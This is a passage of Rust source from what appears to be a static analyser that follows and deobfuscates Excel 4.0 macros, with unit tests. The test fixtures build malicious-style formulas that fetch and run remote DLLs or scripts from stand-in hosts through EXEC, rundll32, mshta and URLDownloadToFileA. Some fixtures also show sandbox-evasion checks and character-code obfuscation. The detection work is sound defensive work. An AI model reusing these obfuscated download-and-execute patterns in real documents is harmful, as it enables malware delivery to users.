                    let Some(end) = self.end_of(place, false, to_end, last_row) else {
                        break;
                    };
                    place = (end.0, end.1 + 1, end.2);
                    // An `ELSE.IF` that is come to from above is asked
                    let asked = match self.cells.get(&end).and_then(|cell| cell.formula.as_ref()) {
                        Some(Expr::Call(name, arguments)) if name == "ELSE.IF" && !to_end => Some(
                            arguments
                                .first()
                                .and_then(|piece| self.eval(piece, end.0, 0))
                                .as_ref()
                                .and_then(truth_of),
                        ),
                        _ => None,
                    };
                    match asked {
                        Some(Some(true)) | None => {}
                        Some(Some(false)) => {
                            place = end;
                            first = Some(Flow::SkipBlock);
                        }
                        Some(None) => {
                            place = end;
                            first = Some(Flow::ChooseBlock);
                        }
                    }
                }
                Flow::SkipLoop => match self.end_of(place, true, false, last_row) {
                    Some(end) => place = (end.0, end.1 + 1, end.2),
                    None => break,
                },
                Flow::Choose(_) | Flow::ChooseBlock => {
                    let ways: Vec<Option<Flow>> = match flow {
                        Flow::Choose(pieces) => pieces
                            .into_iter()
                            .map(|piece| piece.map(|piece| Flow::Choose(vec![Some(piece)])))
                            .collect(),
                        _ => vec![Some(Flow::Next), Some(Flow::SkipBlock)],
                    };
                    // Out of ways: the first is taken
                    let ways = match followed.ways_left {
                        0 => ways.into_iter().take(1).collect::<Vec<_>>(),
                        _ => ways,
                    };
                    followed.ways_left = followed.ways_left.saturating_sub(ways.len() - 1);
                    for way in ways {
                        let (events, undo) = (followed.events.len(), followed.undo.len());
                        let mut frames = frames.clone();
                        // One formula that was chosen is done, then the macro goes on
                        let flow = match way {
                            Some(Flow::Choose(mut pieces)) => {
                                let piece = pieces.pop().flatten().expect("one piece");
                                self.step(&piece, place, &mut frames, followed)
                            }
                            Some(flow) => flow,
                            None => Flow::Next,
                        };
                        self.follow(place, frames, Some(flow), followed);
                        self.take_back(followed, events, undo);
                    }
                    return;
                }
            }
        }
        // The end of a way. The way on which the most was reached and written is kept
        followed.ways += 1;
        let weight = |events: &[Event]| {
            let told = events
                .iter()
                .filter(|event| matches!(event, Event::Told(..)))
                .count();
            (told, events.len())
        };
        if followed.ways == 1 || weight(&followed.events) > weight(&followed.best) {
            followed.best = followed.events.clone();
            followed.best_assumed = self.used_assumed.get();
        }
    }

    /// Where the macros of the workbook start: the cells of the names that Excel runs by
    /// itself, or else the first formula of each macro sheet.
    fn starts(&self) -> Vec<(String, Place)> {
        let mut starts: Vec<(String, Place)> = Vec::new();
        for (name, _) in &self.names {
            let short = name.trim_start_matches("_xlnm.");
            if !["auto_open", "auto_close", "auto_activate"]
                .iter()
                .any(|start| short.starts_with(start))
            {
                continue;
            }
            for here in 0..self.pages.len() {
                if let Some(place) = self.place_named(name, here) {
                    if self.pages[place.0].is_macro && !starts.iter().any(|start| start.1 == place)
                    {
                        starts.push((name.clone(), place));
                    }
                    break;
                }
            }
        }
        if starts.is_empty() {
            let mut first: HashMap<usize, Place> = HashMap::new();
            for (place, cell) in &self.cells {
                if cell.formula.is_some() && self.pages[place.0].is_macro {
                    let known = first.entry(place.0).or_insert(*place);
                    if (place.2, place.1) < (known.2, known.1) {
                        *known = *place;
                    }
                }
            }
            let mut found: Vec<Place> = first.into_values().collect();
            found.sort();
            starts.extend(
                found
                    .into_iter()
                    .map(|place| ("the first formula".to_string(), place)),
            );
        }
        starts.truncate(8);
        starts
    }

    /// Follows the macros from where they start, as Excel runs them: down the column, to
    /// where `GOTO` and `RUN` lead, into the blocks whose question holds and around the
    /// loops. What was written on the way on which the most happened stays written. Given
    /// back are the cells that were written with the formula that wrote each, the telling
    /// functions that were reached, and a line that says how the macros were followed.
    fn followed(&mut self) -> Found {
        let mut built = HashMap::new();
        let mut told = Vec::new();
        let mut said = Vec::new();
        let mut last_row: HashMap<usize, u32> = HashMap::new();
        for (place, cell) in &self.cells {
            if cell.formula.is_some() || cell.value.is_some() {
                let last = last_row.entry(place.0).or_insert(0);
                // Formulas that a macro writes below its end are reached as well
                *last = (*last).max(place.1.saturating_add(256));
            }
        }
        let mut steps = 0;
        // Following has its own count of the pieces that are worked out
        let worked_out = self.steps.get();
        self.assumed.set(true);
        for (name, start) in self.starts() {
            let mut followed = Followed {
                steps,
                ways_left: MOST_WAYS,
                last_row: last_row.clone(),
                ..Followed::default()
            };
            self.used_assumed.set(false);
            self.follow(start, Vec::new(), None, &mut followed);
            let (events, undo) = (0, 0);
            self.take_back(&mut followed, events, undo);
            steps = followed.steps;
            // The way that says the most is gone again, to stay
            let (mut wrote, mut reached) = (0, 0);
            let mut names = HashSet::new();
            for event in &followed.best {
                match event {
                    Event::Wrote(write, by) => {
                        if self.apply(write, None).is_some() {
                            match write {
                                Write::Cell(target, _) => {
                                    if built.insert(*target, *by).is_none() {
                                        wrote += 1;
                                    }
                                }
                                Write::Name(name, _) => {
                                    if names.insert(name.clone()) {
                                        wrote += 1;
                                    }
                                }
                            }
                        }
                    }
                    Event::Told(place, shown, true) => {
                        reached += 1;
                        if !told
                            .iter()
                            .any(|(_, known, _): &(Place, String, String)| known == shown)
                        {
                            told.push((*place, shown.clone(), name.clone()));
                        }
                    }
                    Event::Told(..) => {}
                }
            }
            if wrote > 0 || reached > 0 {
                let mut line = format!(
                    "from {name} at {}: {wrote} cells or names written, {reached} calls worked out that the formulas as written do not show",
                    self.place(start),
                );
                if followed.ways > 1 {
                    line += &format!(
                        ", {} ways tried where the macro asks what cannot be known",
                        followed.ways
                    );
                }
                if followed.best_assumed {
                    line += ", with the answers of an ordinary computer to what it asks about the system";
                }
                said.push(line);
            }
            if steps > MOST_FOLLOWED {
                said.push(format!(
                    "the macros were followed for {MOST_FOLLOWED} steps and no further"
                ));
                break;
            }
        }
        self.assumed.set(false);
        self.steps.set(worked_out);
        (built, told, said)
    }

    /// What a formula writes when it runs: `FORMULA` and its kin put a text or a formula
    /// into a cell, `SET.VALUE` a value, and `SET.NAME` gives a name to a value.
    fn effects(&self, formula: &Expr, here: usize, writes: &mut Vec<Write>) {
        match formula {
            Expr::Unary(_, inner) => self.effects(inner, here, writes),
            Expr::Binary(_, left, right) => {
                self.effects(left, here, writes);
                self.effects(right, here, writes);
            }
            Expr::Join(pieces) => pieces
                .iter()
                .for_each(|piece| self.effects(piece, here, writes)),
            Expr::Call(name, arguments) => {
                let value = |at: usize| {
                    arguments
                        .get(at)
                        .and_then(|piece| self.eval(piece, here, 0))
                };
                match name.as_str() {
                    "FORMULA" | "FORMULA.FILL" | "FORMULA.ARRAY" => {
                        if let (Some(value), Some(place)) =
                            (value(0), self.target(arguments.get(1), here))
                        {
                            writes.push(Write::Cell(place, value));
                        }
                    }
                    "SET.VALUE" => {
                        if let (Some(place), Some(value)) =
                            (self.target(arguments.first(), here), value(1))
                        {
                            writes.push(Write::Cell(place, value));
                        }
                    }
                    "SET.NAME" => {
                        if let (Some(Value::Text(name)), Some(value)) = (value(0), value(1)) {
                            writes.push(Write::Name(name.to_lowercase(), value));
                        }
                    }
                    _ => {}
                }
                arguments
                    .iter()
                    .for_each(|piece| self.effects(piece, here, writes));
            }
            _ => {}
        }
    }

    /// A formula with every piece that can be worked out put in as its value. The cells
    /// that a function writes to or goes to stay as they are.
    fn resolved(&self, formula: &Expr, here: usize) -> Expr {
        let value = self.eval(formula, here, 0);
        match formula {
            Expr::Value(_) | Expr::Missing | Expr::Unknown => formula.clone(),
            // A cell alone is put in only if it holds text: `GOTO(B5)` is to stay readable
            Expr::Cell { .. } | Expr::Name(_) | Expr::Defined(_) => match value {
                Some(Value::Text(text)) if !text.is_empty() => Expr::Value(Value::Text(text)),
                _ => formula.clone(),
            },
            _ if value.is_some() => Expr::Value(value.expect("checked")),
            Expr::Unary(sign, inner) => Expr::Unary(*sign, Box::new(self.resolved(inner, here))),
            Expr::Binary(sign, left, right) => Expr::Binary(
                sign,
                Box::new(self.resolved(left, here)),
                Box::new(self.resolved(right, here)),
            ),
            Expr::Join(pieces) => {
                // Texts that are now side by side become one
                let mut joined: Vec<Expr> = Vec::new();
                for piece in pieces {
                    match (joined.last_mut(), self.resolved(piece, here)) {
                        (
                            Some(Expr::Value(Value::Text(before))),
                            Expr::Value(Value::Text(text)),
                        ) => before.push_str(&text),
                        (_, piece) => joined.push(piece),
                    }
                }
                Expr::Join(joined)
            }
            Expr::Call(name, arguments) => {
                let kept = |at: usize| match name.as_str() {
                    "FORMULA" | "FORMULA.FILL" | "FORMULA.ARRAY" => at == 1,
                    "SET.VALUE" => at == 0,
                    "GOTO" | "RUN" | "SELECT" | "ACTIVATE" => true,
                    _ => false,
                };
                let arguments = arguments
                    .iter()
                    .enumerate()
                    .map(|(at, piece)| match kept(at) {
                        true => piece.clone(),
                        false => self.resolved(piece, here),
                    });
                Expr::Call(name.clone(), arguments.collect())
            }
        }
    }

    /// Notes what `GET.WORKSPACE` is asked for in a formula.
    fn questions(features: &mut DocumentFeatures, label: &str, formula: &Expr) {
        match formula {
            Expr::Unary(_, inner) => Self::questions(features, label, inner),
            Expr::Binary(_, left, right) => {
                Self::questions(features, label, left);
                Self::questions(features, label, right);
            }
            Expr::Join(pieces) => pieces
                .iter()
                .for_each(|piece| Self::questions(features, label, piece)),
            Expr::Call(name, arguments) => {
                if let ("GET.WORKSPACE", Some(Expr::Value(Value::Number(number)))) =
                    (name.as_str(), arguments.first())
                {
                    if let Some(asked) = xlm::asked(*number) {
                        features.found(
                            "xlm_checks_environment",
                            "An Excel 4.0 macro asks about the system it runs on, as macros do to hide from analysis",
                            2,
                            &format!("{label}: GET.WORKSPACE({}) asks for {asked}", xlm::number_text(*number)),
                        );
                    }
                }
                arguments
                    .iter()
                    .for_each(|piece| Self::questions(features, label, piece));
            }
            _ => {}
        }
    }

    /// Goes through the formulas of the macro sheets down each column, as Excel runs them,
    /// notes what they write, and reports the formulas that say more once their pieces are
    /// worked out.
    fn run(&mut self, features: &mut DocumentFeatures) {
        let mut order: Vec<Place> = self
            .cells
            .iter()
            .filter(|(place, cell)| cell.formula.is_some() && self.pages[place.0].is_macro)
            .map(|(place, _)| *place)
            .collect();
        if order.is_empty() {
            return;
        }
        order.sort_by_key(|place| (place.0, place.2, place.1));
        // First the macros are followed as Excel runs them. What that wrote is settled:
        // going through all formulas afterwards finds what lies off the way, and leaves
        // what a loop has built as it is
        let (followed_built, told, said) = self.followed();
        let settled: HashSet<Place> = followed_built.keys().copied().collect();
        let settled_names: HashSet<String> = self.set.keys().cloned().collect();
        let mut written: Vec<Place> = followed_built
            .keys()
            .filter(|place| {
                self.cells
                    .get(place)
                    .is_some_and(|cell| cell.formula.is_some())
            })
            .copied()
            .collect();
        written.sort_by_key(|place| (place.0, place.2, place.1));
        let mut known: HashSet<Place> = order.iter().copied().collect();
        for place in written {
            if order.len() < MOST_FORMULAS && known.insert(place) {
                order.push(place);
            }
        }
        // The cells that were written to, and the formula that did it
        let mut built: HashMap<Place, Place> = followed_built;
        for _ in 0..PASSES {
            let mut changed = false;
            let mut at = 0;
            while at < order.len() {
                let place = order[at];
                at += 1;
                let Some(formula) = self.cells.get(&place).and_then(|cell| cell.formula.clone())
                else {
                    continue;
                };
                let mut writes = Vec::new();
                self.effects(&formula, place.0, &mut writes);
                for write in writes {
                    match write {
                        Write::Name(name, _) if settled_names.contains(&name) => {}
                        Write::Cell(target, _) if settled.contains(&target) => {}
                        Write::Name(name, value) => {
                            if self.set.get(&name) != Some(&value) {
                                self.set.insert(name, value);
                                changed = true;
                            }
                        }
                        Write::Cell(target, value) => {
                            let Some(cell) = self.cell(target) else {
                                continue;
                            };
                            if cell.written.as_ref() == Some(&value) {
                                continue;
                            }
                            // A text that starts with `=` is a formula
                            let formula = match &value {
                                Value::Text(text) if text.starts_with('=') => {
                                    xlm::parse(text, Some((target.1, target.2)))
                                }
                                _ => None,
                            };
                            let is_formula = formula.is_some();
                            cell.value = (!is_formula).then(|| value.clone());
                            cell.formula = formula;
                            cell.written = Some(value);
                            changed = true;
                            built.insert(target, place);
                            if is_formula && order.len() < MOST_FORMULAS && known.insert(target) {
                                order.push(target);
                            }
                        }
                    }
                }
            }
            if !changed {
                break;
            }
        }

        let mut reported: Vec<(String, String)> = Vec::new();
        for place in &order {
            let Some(formula) = self.cells.get(place).and_then(|cell| cell.formula.as_ref()) else {
                continue;
            };
            let label = self.place(*place);
            Self::questions(features, &label, formula);
            // What was reached when the macro was followed is reported as it was then
            // if that is other than what the cells say in the end
            let in_the_end = xlm::show(&self.resolved(formula, place.0));
            let reached: Vec<&(Place, String, String)> = told
                .iter()
                .filter(|(at, shown, _)| at == place && *shown != in_the_end)
                .collect();
            if !reached.is_empty() {
                for (_, shown, name) in reached {
                    let label = match built.get(place) {
                        Some(by) => format!(
                            "{label}, written by {}, reached from {name}",
                            self.place(*by)
                        ),
                        None => format!("{label}, reached from {name}"),
                    };
                    if reported.len() < MOST_REPORTED {
                        reported.push((label, shown.clone()));
                    }
                }
                continue;
            }
            let resolved = self.resolved(formula, place.0);
            let label = match built.get(place) {
                Some(by) => format!("{label}, written by {}", self.place(*by)),
                None => {
                    // Reported is a formula in which text shows that was not there before
                    let (mut before, mut after) = (Vec::new(), Vec::new());
                    texts_in(formula, &mut before);
                    texts_in(&resolved, &mut after);
                    if !after
                        .iter()
                        .any(|text| text.chars().count() >= 4 && !before.contains(text))
                    {
                        continue;
                    }
                    label
                }
            };
            if reported.len() < MOST_REPORTED {
                reported.push((label, xlm::show(&resolved)));
            }
        }
        if self.steps.get() > MOST_STEPS {
            features.analysis_notes.push(
                "the formulas of the Excel 4.0 macros build more than was worked out: the rest stays as it is written".into(),
            );
        }
        // The telling functions that were reached on the way and are not reported yet
        for (place, shown, name) in told {
            if reported.len() < MOST_REPORTED
                && !order.contains(&place)
                && !reported.iter().any(|(_, known)| *known == shown)
            {
                reported.push((format!("{}, reached from {name}", self.place(place)), shown));
            }
        }
        for line in said {
            features.found(
                "xlm_followed",
                "The Excel 4.0 macros were followed from their start as Excel runs them, without running them",
                0,
                &line,
            );
        }
        if reported.is_empty() {
            return;
        }
        let whole: Vec<&str> = reported.iter().map(|(_, shown)| shown.as_str()).collect();
        crate::decode::worked_out(features, whole.join("\n"), "Excel 4.0 formulas");
        for (label, shown) in &reported {
            features.found(
                "xlm_worked_out",
                "What an Excel 4.0 macro builds while it runs was worked out from its cells",
                0,
                &format!("{label}: {shown}"),
            );
            xlm::text_formula(features, label, shown);
        }
    }

    /// Looks for text that is packed into the cells of a sheet.
    fn packed(&self, features: &mut DocumentFeatures) {
        let mut found: Vec<(String, &str, String)> = Vec::new();
        for (index, page) in self.pages.iter().enumerate() {
            let mut cells: Vec<(u32, u32, &Value)> = self
                .cells
                .iter()
                .filter(|(place, _)| place.0 == index)
                .filter_map(|(place, cell)| Some((place.1, place.2, cell.value.as_ref()?)))
                .collect();
            if cells.len() < 2 {
                continue;
            }
            cells.sort_by_key(|cell| (cell.0, cell.1));
            let whole = |value: &Value| match value {
                Value::Number(number) if number.fract() == 0.0 && *number >= 0.0 => {
                    Some(*number as u64)
                }
                _ => None,
            };

            // Numbers that are character codes, along the rows and down the columns
            let mut down = cells.clone();
            down.sort_by_key(|cell| (cell.1, cell.0));
            for cells in [&cells, &down] {
                let mut run = String::new();
                let mut runs = Vec::new();
                for (_, _, value) in cells.iter() {
                    if let Value::Number(_) = value {
                        match whole(value) {
                            Some(code @ (9 | 10 | 13 | 32..=126)) => run.push(code as u8 as char),
                            _ => runs.push(std::mem::take(&mut run)),
                        }
                    }
                }
                runs.push(run);
                for run in runs {
                    if run.len() >= SHORTEST_PACKED && telling(&run) {
                        found.push((page.label.clone(), "numbers in cells", run));
                    }
                }
            }

            // Numbers that say where the character belongs whose code is the number of
            // their row
            let mut places: Vec<(u64, u32)> = cells
                .iter()
                .filter_map(|(row, _, value)| Some((whole(value)?, *row + 1)))
                .collect();
            places.sort();
            let first = places.first().map_or(0, |place| place.0);
            let in_order = first <= 1
                && places.len() >= SHORTEST_PACKED
                && places
                    .iter()
                    .enumerate()
                    .all(|(at, place)| place.0 == first + at as u64)
                && places.iter().all(|place| (32..=126).contains(&place.1));
            if in_order {
                let text: String = places.iter().map(|place| place.1 as u8 as char).collect();
                if telling(&text) {
                    found.push((page.label.clone(), "the rows of numbered cells", text));
                }
            }

            // A text whose letters are shifted by the digits of another text
            let texts: Vec<&str> = cells
                .iter()
                .filter_map(|(_, _, value)| match value {
                    Value::Text(text) if (16..=LONGEST_TEXT).contains(&text.len()) => {
                        Some(text.as_str())
                    }
                    _ => None,
                })
                .collect();
            let is_digits = |text: &str| text.bytes().all(|byte| byte.is_ascii_digit());
            for digits in texts.iter().filter(|text| is_digits(text)).take(8) {
                for text in texts.iter().filter(|text| !is_digits(text)).take(200) {
                    if text.chars().count() > digits.len() {
                        continue;
                    }
                    let shifted: Option<String> = text
                        .chars()
                        .zip(digits.bytes())
                        .map(|(letter, digit)| {
                            char::from_u32(letter as u32 + (digit - b'0') as u32)
                                .filter(|shifted| (' '..='~').contains(shifted))
                        })
                        .collect();
                    if let Some(shifted) = shifted.filter(|text| telling(text) || names_hosts(text))
                    {
                        found.push((page.label.clone(), "letters shifted by digits", shifted));
                    }
                }
            }
        }
        found.dedup_by(|next, before| next.2 == before.2);
        for (label, how, text) in found.into_iter().take(MOST_PACKED) {
            let shown: String = text.chars().take(120).collect();
            features.found(
                "cell_packed_text",
                "Text is packed into the cells of a sheet, as numbers or as shifted letters",
                3,
                &format!("{label}: {how}: {shown}"),
            );
            crate::decode::worked_out(features, text, how);
        }
    }

    /// Works out what the workbook builds and reports it. To be called when all its parts
    /// are read.
    pub fn finish(mut self, features: &mut DocumentFeatures) {
        if self.cells.is_empty() && self.sharing.is_empty() {
            return;
        }
        for (place, number) in std::mem::take(&mut self.sharing) {
            if let Some(text) = self.texts.get(number).cloned() {
                self.value(place, Value::Text(text));
            }
        }
        // The parts get the names of their sheets
        for (name, id) in &self.listed {
            let Some((_, part)) = self.related.iter().find(|related| related.0 == *id) else {
                continue;
            };
            let part = part.trim_start_matches('/');
            for page in self.pages.iter_mut().filter(|page| page.name.is_empty()) {
                if page.label.to_lowercase().ends_with(part) {
                    page.name = name.clone();
                }
            }
        }
        if self.full {
            features.analysis_notes.push(format!(
                "the workbook has more than {MOST_CELLS} cells: the rest was not kept"
            ));
        }
        self.run(features);
        self.packed(features);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    type Cells<'a> = &'a [(&'a str, &'a str)];

    /// A workbook from its sheets: the name of each, whether it is a macro sheet, and its
    /// cells. What starts with `=` is a formula, what is a number a number, all else text.
    fn book(sheets: &[(&str, bool, Cells)]) -> Book {
        let mut book = Book::default();
        for (name, is_macro, cells) in sheets {
            let page = book.sheet(name, name, *is_macro, false);
            for (at, content) in cells.iter() {
                let (row, column) = xlm::cell_at(at, None).expect("a cell");
                let place = (page, row, column);
                match (content.strip_prefix('='), content.parse::<f64>()) {
                    (Some(formula), _) => book.formula(
                        place,
                        xlm::parse(formula, Some((row, column))).expect("a formula"),
                    ),
                    (None, Ok(number)) => book.value(place, Value::Number(number)),
                    (None, Err(_)) => book.value(place, Value::Text(content.to_string())),
                }
            }
        }
        book
    }

    fn examined(book: Book) -> DocumentFeatures {
        let mut features = DocumentFeatures::default();
        book.finish(&mut features);
        features
    }

    fn evidence<'a>(features: &'a DocumentFeatures, id: &str) -> Vec<&'a str> {
        features
            .indicators
            .iter()
            .filter(|indicator| indicator.id == id)
            .flat_map(|indicator| indicator.evidence.iter().map(String::as_str))
            .collect()
    }

    #[test]
    fn text_that_is_joined_from_cells_is_worked_out() {
        let features = examined(book(&[(
            "Macro1",
            true,
            &[
                ("A1", "=CHAR(104)&CHAR(116)&CHAR(116)&CHAR(112)"),
                ("A2", "=A1&\"://198.51.100.7/\"&MID(C1,3,1)&LOWER(\".DLL\")"),
                ("A3", "=EXEC(\"rundll32 \"&A2)"),
                ("A4", "=IF(1+1=2,HALT(),GOTO(A1))"),
                ("C1", "xxa"),
            ],
        )]));
        assert_eq!(
            evidence(&features, "xlm_worked_out"),
            [
                "Macro1 A1: \"http\"",
                "Macro1 A2: \"http://198.51.100.7/a.dll\"",
                "Macro1 A3: EXEC(\"rundll32 http://198.51.100.7/a.dll\")",
            ]
        );
        assert_eq!(
            evidence(&features, "xlm_runs_program"),
            ["Macro1 A3: EXEC(\"rundll32 http://198.51.100.7/a.dll\")"]
        );
        assert_eq!(
            evidence(&features, "hidden_url"),
            ["Excel 4.0 formulas: http://198.51.100.7/a.dll"]
        );
        assert_eq!(features.decoded.len(), 1);
        assert_eq!(features.decoded[0].chain, "Excel 4.0 formulas");
    }

    #[test]
    fn formulas_that_a_macro_writes_are_read() {
        // The formula in A2 writes one into B1, which writes one into B2. The name is set
        // while the macro runs, and the cell R1C3 is named by its row and column
        let features = examined(book(&[(
            "Macro1",
            true,
            &[
                ("A1", "=SET.NAME(\"where\",\"c:\\a.dll\")"),
                ("A2", "=FORMULA.FILL(\"=FORMULA(\"\"=CALL(\"\"\"\"urlmon\"\"\"\",\"\"\"\"URLDownloadToFileA\"\"\"\",\"\"\"\"JJCCJJ\"\"\"\",0,R1C3,where,0,0)\"\",R[1]C)\",B1)"),
                ("A3", "=SET.VALUE(C1,\"https://example.test/\"&CHAR(97))"),
                ("C1", "nothing yet"),
            ],
        )]));
        let worked = evidence(&features, "xlm_worked_out");
        assert!(worked.contains(
            &"Macro1 B2, written by Macro1 B1: CALL(\"urlmon\",\"URLDownloadToFileA\",\"JJCCJJ\",0,\"https://example.test/a\",\"c:\\a.dll\",0,0)"
        ), "{worked:?}");
        assert!(features.has("xlm_runs_program"));
        assert!(features.text.contains("https://example.test/a"));
    }

    #[test]
    fn cells_of_other_sheets_and_names_are_followed() {
        let mut book = book(&[
            ("Data", false, &[("B2", "cmd /c "), ("B3", "calc")]),
            (
                "Macro1",
                true,
                &[("A1", "=EXEC(Data!B2&'data'!$B$3&tail&linked)")],
            ),
        ]);
        book.name("tail", xlm::parse("Data!B4", None));
        book.name(
            "linked",
            Some(Expr::Cell {
                sheet: Sheet::Linked(0),
                row: 4,
                column: 1,
            }),
        );
        book.list("Macro1", "");
        book.list("Data", "");
        book.link(1);
        // The cells of the data sheet hold shared texts
        let data = book.sheet("Data", "", false, false);
        book.shares((data, 3, 1), 1);
        book.shares((data, 4, 1), 0);
        book.text(".exe".into());
        book.text(" /a".into());
        assert_eq!(
            evidence(&examined(book), "xlm_worked_out"),
            ["Macro1 A1: EXEC(\"cmd /c calc /a.exe\")"]
        );
    }

    #[test]
    fn what_is_asked_about_the_system_is_said() {
        let features = examined(book(&[(
            "Macro1",
            true,
            &[
                ("A1", "=IF(GET.WORKSPACE(13)<770,CLOSE(FALSE),)"),
                ("A2", "=IF(GET.WORKSPACE(19),,CLOSE(TRUE))"),
                ("A3", "=GET.WORKSPACE(99)+NOW()"),
            ],
        )]));
        assert_eq!(
            evidence(&features, "xlm_checks_environment"),
            [
                "Macro1 A1: GET.WORKSPACE(13) asks for the width of the window",
                "Macro1 A2: GET.WORKSPACE(19) asks for whether there is a mouse",
            ]
        );
        assert!(!features.has("xlm_worked_out"));
    }

    #[test]
    fn text_that_is_packed_into_cells_is_unpacked() {
        // Character codes down a column, among other numbers
        let address = "http://198.51.100.7/files/a.exe";
        let rows: Vec<(String, String)> = address
            .bytes()
            .enumerate()
            .map(|(row, code)| (format!("C{}", row + 2), code.to_string()))
            .chain([
                ("C1".to_string(), "20000".to_string()),
                ("A1".to_string(), "7".to_string()),
            ])
            .collect();
        let cells: Vec<(&str, &str)> = rows
            .iter()
            .map(|(at, code)| (at.as_str(), code.as_str()))
            .collect();
        let features = examined(book(&[("Sheet1", false, &cells)]));
        assert_eq!(
            evidence(&features, "cell_packed_text"),
            [format!("Sheet1: numbers in cells: {address}")]
        );
        assert_eq!(
            evidence(&features, "hidden_url"),
            [format!("numbers in cells: {address}")]
        );

        // Each number says where the character of its row belongs
        let command = "mshta http://a.test/b";
        let mut book = Book::default();
        let page = book.sheet("Sheet2", "", false, false);
        for (at, code) in command.bytes().enumerate() {
            book.value(
                (page, code as u32 - 1, at as u32),
                Value::Number(at as f64 + 1.0),
            );
        }
        assert_eq!(
            evidence(&examined(book), "cell_packed_text"),
            [format!("Sheet2: the rows of numbered cells: {command}")]
        );

        // Letters that are shifted by the digits of another cell
        let hosts = "example.test/files/a.dllE,other.example/b.dll";
        let digits: String = (0..hosts.len() + 3)
            .map(|at| char::from(b'0' + (at * 7 % 10) as u8))
            .collect();
        let shifted: String = hosts
            .bytes()
            .zip(digits.bytes())
            .map(|(letter, digit)| (letter - (digit - b'0')) as char)
            .collect();
        let features = examined(book_of_texts(&[
            &digits,
            &shifted,
            "a text that says nothing at all",
        ]));
        assert_eq!(
            evidence(&features, "cell_packed_text"),
            [format!("Sheet1: letters shifted by digits: {hosts}")]
        );
    }

    #[test]
    fn a_loop_that_builds_a_text_is_followed() {
        // Each letter of the command is one more than it is written, and a loop puts it right
        let features = examined(book(&[(
            "Macro1",
            true,
            &[
                ("A1", "=SET.VALUE(C1,\"\")"),
                ("A2", "=FOR(\"i\",1,LEN(D1))"),
                ("A3", "=SET.VALUE(C1,C1&CHAR(CODE(MID(D1,i,1))-1))"),
                ("A4", "=NEXT()"),
                ("A5", "=EXEC(C1)"),
                ("A6", "=HALT()"),
                ("A7", "=EXEC(\"never \"&C1)"),
                ("D1", "dbmd/fyf"),
            ],
        )]));
        assert_eq!(
            evidence(&features, "xlm_runs_program"),
            [
                "Macro1 A5: EXEC(\"calc.exe\")",
                "Macro1 A7: EXEC(\"never calc.exe\")",
            ]
        );
        assert_eq!(
            evidence(&features, "xlm_followed"),
            ["from the first formula at Macro1 A1: 1 cells or names written, 1 calls worked out that the formulas as written do not show"]
        );
    }

    #[test]
    fn blocks_jumps_and_other_macros_are_followed() {
        let mut book = book(&[(
            "Macro1",
            true,
            &[
                // Not the start: the name says where that is
                ("A1", "=EXEC(\"decoy \"&C2)"),
                ("A2", "=HALT()"),
                ("B1", "=SET.VALUE(C1,0)"),
                ("B2", "=WHILE(C1<3)"),
                ("B3", "=SET.VALUE(C2,C2&\"ab\")"),
                ("B4", "=SET.VALUE(C1,C1+1)"),
                ("B5", "=NEXT()"),
                ("B6", "=IF(LEN(C2)=6)"),
                ("B7", "=RUN(E1)"),
                ("B8", "=ELSE()"),
                ("B9", "=SET.VALUE(C2,\"wrong\")"),
                ("B10", "=END.IF()"),
                ("B11", "=GOTO(F1)"),
                ("B12", "=SET.VALUE(C2,\"skipped\")"),
                ("E1", "=SET.VALUE(C3,C2&\"!\")"),
                ("E2", "=RETURN()"),
                ("F1", "=EXEC(\"cmd /c \"&C3&C2)"),
                ("F2", "=HALT()"),
            ],
        )]);
        book.name(
            "Auto_Open",
            Some(Expr::Cell {
                sheet: Sheet::Same,
                row: 0,
                column: 1,
            }),
        );
        let features = examined(book);
        let runs = evidence(&features, "xlm_runs_program");
        assert!(
            runs.contains(&"Macro1 F1: EXEC(\"cmd /c ababab!ababab\")"),
            "{runs:?}"
        );
        assert!(evidence(&features, "xlm_followed")[0].starts_with("from auto_open at Macro1 B1: "));
    }

    #[test]
    fn what_a_macro_asks_about_the_system_is_answered_while_it_is_followed() {
        let features = examined(book(&[(
            "Macro1",
            true,
            &[
                ("A1", "=IF(GET.WORKSPACE(13)<770,CLOSE(FALSE),)"),
                (
                    "A2",
                    "=IF(ISNUMBER(SEARCH(\"Windows\",GET.WORKSPACE(1))),,CLOSE(TRUE))",
                ),
                ("A3", "=SET.NAME(\"k\",IF(GET.WORKSPACE(19),1,7))"),
                ("A4", "=FOR(\"i\",1,LEN(D1))"),
                ("A5", "=SET.VALUE(C1,C1&CHAR(CODE(MID(D1,i,1))-k))"),
                ("A6", "=NEXT()"),
                ("A7", "=EXEC(C1)"),
                ("A8", "=HALT()"),
                ("D1", "dbmd"),
            ],
        )]));
        assert_eq!(
            evidence(&features, "xlm_runs_program"),
            ["Macro1 A7: EXEC(\"calc\")"]
        );
        let followed = evidence(&features, "xlm_followed");
        assert!(
            followed[0].ends_with(
                "with the answers of an ordinary computer to what it asks about the system"
            ),
            "{followed:?}"
        );
        // The questions are still reported as questions
        assert!(!evidence(&features, "xlm_checks_environment").is_empty());
    }

    #[test]
    fn both_ways_are_followed_where_a_macro_asks_what_cannot_be_known() {
        // The day of the month is not known: one way ends, the other builds a command
        let features = examined(book(&[(
            "Macro1",
            true,
            &[
                ("A1", "=IF(DAY(NOW())>15,GOTO(B1),GOTO(A3))"),
                ("A2", "=HALT()"),
                ("A3", "=CLOSE(FALSE)"),
                ("B1", "=IF(GET.DOCUMENT(88)=\"x\")"),
                ("B2", "=HALT()"),
                ("B3", "=END.IF()"),
                ("B4", "=FOR(\"n\",1,3)"),
                ("B5", "=SET.VALUE(C1,C1&n)"),
                ("B6", "=NEXT()"),
                ("B7", "=EXEC(\"run\"&C1)"),
                ("B8", "=HALT()"),
            ],
        )]));
        assert_eq!(
            evidence(&features, "xlm_runs_program"),
            ["Macro1 B7: EXEC(\"run123\")"]
        );
        let followed = evidence(&features, "xlm_followed");
        assert!(
            followed[0].contains("3 ways tried where the macro asks what cannot be known"),
            "{followed:?}"
        );
    }

    #[test]
    fn macros_without_an_end_are_followed_only_so_far() {
        let started = std::time::Instant::now();
        // A macro that goes to itself, one that runs itself, a loop without an end, and
        // very many questions without an answer
        let mut cells: Vec<(String, String)> = vec![
            ("A1".into(), "=GOTO(A1)".into()),
            ("B1".into(), "=RUN(B1)".into()),
            ("C1".into(), "=WHILE(TRUE)".into()),
            ("C2".into(), "=SET.VALUE(H1,H1&\"a\")".into()),
            ("C3".into(), "=NEXT()".into()),
            ("D1".into(), "=NEXT()".into()),
            ("D2".into(), "=ELSE()".into()),
            ("D3".into(), "=END.IF()".into()),
            ("D4".into(), "=BREAK()".into()),
